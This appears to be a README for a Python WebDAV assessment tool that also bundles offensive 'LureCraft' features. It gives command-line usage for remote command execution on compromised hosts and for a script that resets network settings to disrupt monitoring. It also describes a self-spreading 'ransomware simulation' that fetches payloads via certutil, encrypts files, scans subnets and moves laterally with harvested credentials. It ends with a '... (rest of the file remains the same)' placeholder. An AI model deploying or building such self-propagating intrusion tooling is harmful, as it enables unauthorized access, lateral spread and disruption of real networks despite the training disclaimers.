# Enhanced WebDAV Security Assessment Tool (EWT)

The Enhanced WebDAV Security Assessment Tool (EWT) is a Python-based command-line utility designed to help security professionals assess the security posture of WebDAV servers. It focuses on testing how servers handle potentially malicious file uploads and path manipulations, with a special emphasis on payloads embedded within SVG and CSS files.

**SECURITY NOTICE:** This tool is intended for authorized security assessment and educational purposes ONLY. Misuse of this tool on systems for which you do not have explicit, written permission is illegal and unethical. The developers assume no liability and are not responsible for any misuse or damage caused by this program. All actions that involve server interaction can be logged.

## Features

*   **Flexible WebDAV Client**: Interacts with WebDAV servers using PUT, GET, DELETE, and PROPFIND (for directory listing). Supports basic authentication and SSL/TLS.
*   **SVG Payload Generation & Testing**:
    *   Generates various types of SVG payloads designed to test for XSS and other vulnerabilities when SVGs are served and rendered.
*   **CSS Payload Generation & Testing**:
    *   Generates CSS payloads to test for data exfiltration capabilities and other CSS-based attack vectors.
*   **Test Orchestration**:
    *   Run single, targeted tests against a WebDAV server.
    *   Execute batches of tests defined in a JSON configuration file.
*   **Integrated WebDAV Server**: A lightweight, scriptable WebDAV server for hosting payloads locally.

## LureCraft: Offensive Operations

Beyond its core WebDAV assessment capabilities, this tool suite includes **LureCraft**, a powerful set of features for red team operators and penetration testers focused on initial access, lateral movement, and post-exploitation.

### Remote Command Execution & Deployment
The `remote` command provides a unified interface for executing commands on compromised hosts. On Windows, commands are executed via WMI. On Linux, SSH is used.

**Usage Examples:**
```bash
# Execute a command on Linux (SSH)
python ewt_cli.py remote exec --os linux --target <TARGET_IP> --user <USER> --key-file /path/to/id_rsa "uname -a"

# Execute a command on Windows (WMI)
python ewt_cli.py remote exec --os windows --target <TARGET_IP> --user <USER> --password <PASSWORD> "whoami"
```

### Network Disruption & Persistence
The `deploy-netreset` command deploys a script to Debian/Ubuntu targets that reconfigures network interfaces to use DHCP and resets DNS. This can be used to disrupt monitoring, break hardcoded configurations, or establish a foothold in an environment.

```bash
python ewt_cli.py remote deploy-netreset --target <TARGET_IP> --user <USER> --password <PASSWORD> --apply
```

### Ransomware Simulation (SOC Training)
**WARNING:** This is a non-destructive training tool. Only run it in a controlled environment where you have explicit permission.

This feature simulates a ransomware attack to test an organization's detection and response procedures. It uses a reversible cipher, spreads laterally, and displays a WannaCry-style TUI.

#### How it Works
1.  **Initial Deployment**: The operator uses the `deploy-ransomware` command to transfer the simulation scripts to an initial target.
    *   **On Windows**, this uses `certutil.exe` to download the scripts from the operator's WebDAV server. Execution is handled by a PowerShell wrapper (`Invoke-Ransomware.ps1`) for reliability.
    *   **On Linux**, the scripts are transferred directly via SCP.
2.  **Local Execution**: The propagation script starts on the target, "encrypting" files in the specified directory and launching the full-screen WannaCry TUI.
3.  **Propagation**: The script then scans the local /24 subnet for other hosts with open SMB (445) or SSH (22) ports.
4.  **Lateral Movement**: Using a list of credentials, it attempts to authenticate to the newly discovered hosts.
5.  **Chain Reaction**: If successful, it repeats step 1, deploying and executing the simulation on the new host, continuing the spread.

#### Simulation Credentials
For the simulation to spread, it needs credentials to authenticate to other machines.
*   A file named `simulation_credentials.json.example` is provided.
*   **You must copy this file to `simulation_credentials.json`** and populate it with usernames and passwords that are valid in your test environment.
*   The `propagate_ransomware.py` script will load credentials from `simulation_credentials.json` to attempt lateral movement.

#### Usage
**1. Configure Credentials:**
Copy `simulation_credentials.json.example` to `simulation_credentials.json` and edit it.

**2. Start the WebDAV server (for Windows targets):**
```bash
python ewt_cli.py serve
```

**3. Deploy the simulation:**
```bash
# Windows Target
python ewt_cli.py remote deploy-ransomware --os windows --target <TARGET_IP> --user <USER> --password <PASSWORD> --start-path "C:\\Users\\Public\\Documents" --webdav-url http://<YOUR_IP>:8080

# Linux Target
python ewt_cli.py remote deploy-ransomware --os linux --target <TARGET_IP> --user <USER> --key-file /path/to/id_rsa --start-path /home
```

**4. Decrypt and restore files:**
After the exercise, run the decryptor on each affected machine to restore files and terminate the ransomware screen.
```bash
python decryptor.py /path/to/encrypted/directory
```

## Installation
... (rest of the file remains the same)
